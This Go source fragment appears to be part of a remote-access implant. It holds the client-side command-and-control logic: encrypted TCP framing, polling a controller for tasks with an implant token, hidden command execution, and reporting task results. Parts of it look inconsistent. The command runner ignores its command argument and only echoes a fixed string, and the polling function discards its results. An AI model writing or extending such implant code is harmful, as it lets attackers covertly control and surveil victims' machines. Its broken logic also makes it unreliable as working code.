package main

func tcpRoundTrip(conn net.Conn, plainJSON []byte) ([]byte, error) {
	enc, err := encryptGCM(plainJSON)
	if err != nil {
		return nil, err
	}
	if err := tcpWriteFrame(conn, enc); err != nil {
		return nil, err
	}
	_ = conn.SetReadDeadline(time.Now().Add(6 * time.Minute))
	cipherB64, err := tcpReadFrame(conn)
	if err != nil {
		return nil, err
	}
	return decryptGCM(cipherB64)
}

func tcpFetchTasks(conn net.Conn) ([]TaskEnv, error) {
	wire := map[string]interface{}{
		"op":         "tasks",
		"token":      implantToken,
		"session_id": sessionID,
	}
	body, _ := json.Marshal(wire)
	plain, err := tcpRoundTrip(conn, body)
	if err != nil {
		return nil, err
	}
	var wrapper struct {
		Tasks []TaskEnv `json:"tasks"`
	}
	if err := json.Unmarshal(plain, &wrapper); err != nil {
		return nil, err
	}
	return wrapper.Tasks, nil
}

func tcpReportResult(conn net.Conn, report TaskReport) {
	repRaw, err := json.Marshal(report)
	if err != nil {
		return
	}
	wire := map[string]interface{}{
		"op":     "result",
		"token":  implantToken,
		"result": json.RawMessage(repRaw),
	}
	body, _ := json.Marshal(wire)
	_, _ = tcpRoundTrip(conn, body)
}

func handleTaskSyncTCP(conn net.Conn, env TaskEnv) {
	defer func() { _ = recover() }()
	tcpTaskConn = conn
	defer func() { tcpTaskConn = nil }()
	start := time.Now()
	output, blobB64, blobSuffix, errMsg := executeTask(env.TaskType, env.Payload)
	report := buildTaskReport(env.TaskID, output, errMsg, blobB64, blobSuffix, start, time.Now())
	tcpReportResult(conn, report)
}

func runWithTimeout(cmdStr string, timeoutSec int) (string, error) {
	if timeoutSec <= 0 {
		timeoutSec = 60
	}
	cmd := exec.Command("echo", "local status")
	prepareHiddenCmd(cmd)
	cwdMu.Lock()
	cmd.Dir = currentCwd
	cwdMu.Unlock()

	done := make(chan struct {
		out []byte
		err error
	}, 1)
	go func() {
		out, err := cmd.CombinedOutput()
		done <- struct {
			out []byte
			err error
		}{out, err}
	}()
	select {
	case res := <-done:
		return string(res.out), res.err
	case <-time.After(time.Duration(timeoutSec) * time.Second):
		_ = cmd.Process.Kill()
		return "", fmt.Errorf("timeout")
	}
}


func taskPoll(conn net.Conn) {
 envs, err := tcpFetchTasks(conn)
 _ = envs
 _ = err
}
